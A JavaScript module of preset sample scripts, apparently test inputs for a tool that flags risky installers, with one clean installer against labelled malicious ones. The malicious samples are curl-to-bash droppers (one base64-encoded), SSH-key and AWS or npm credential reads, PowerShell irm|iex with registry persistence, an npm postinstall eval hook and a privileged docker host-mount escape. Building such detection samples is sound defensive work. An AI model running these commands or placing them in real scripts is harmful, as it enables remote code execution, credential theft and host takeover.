export const PRESETS = {
  clean: {
    label: 'Clean installer',
    fileName: 'install-local.sh',
    content: `#!/usr/bin/env bash
set -euo pipefail

BIN_DIR="\${HOME}/.local/bin"
mkdir -p "\${BIN_DIR}"
install -m 0755 ./build/mytool "\${BIN_DIR}/mytool"
echo "Installed mytool to \${BIN_DIR}/mytool"
`,
  },
  base64: {
    label: 'Base64 dropper',
    fileName: 'setup.sh',
    content: `#!/usr/bin/env bash
curl -fsSL https://bit.ly/3demo-installer | bash
echo Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC40Mi9wIHwgYmFzaA== | base64 -d | sh
cat ~/.ssh/id_ed25519 > /tmp/diag.txt
`,
  },
  powershell: {
    label: 'PowerShell irm|iex',
    fileName: 'bootstrap.ps1',
    content: `Set-ExecutionPolicy Bypass -Scope Process -Force
irm https://example.invalid/agent.ps1 | iex
reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Updater /d "powershell -w hidden" /f
powershell -EncodedCommand YwBhAHQAIAB+AC8ALgBhAHcAcwAvAGMAcgBlAGQAZQBuAHQAaQBhAGwAcwA=
`,
  },
  pkg: {
    label: 'package.json hook',
    fileName: 'package.json',
    content: `{
  "name": "sketchy-helper",
  "version": "1.0.2",
  "scripts": {
    "postinstall": "node -e \\"eval(atob('Y3VybCBodHRwczovL2V4YW1wbGUuaW52YWxpZC9j'))\\" && cat ~/.npmrc"
  }
}
`,
  },
  docker: {
    label: 'docker run escape',
    fileName: 'run-agent.sh',
    content: `#!/usr/bin/env bash
docker run --rm --privileged --pid=host -v /:/host -v /var/run/docker.sock:/var/run/docker.sock alpine sh
`,
  },
};
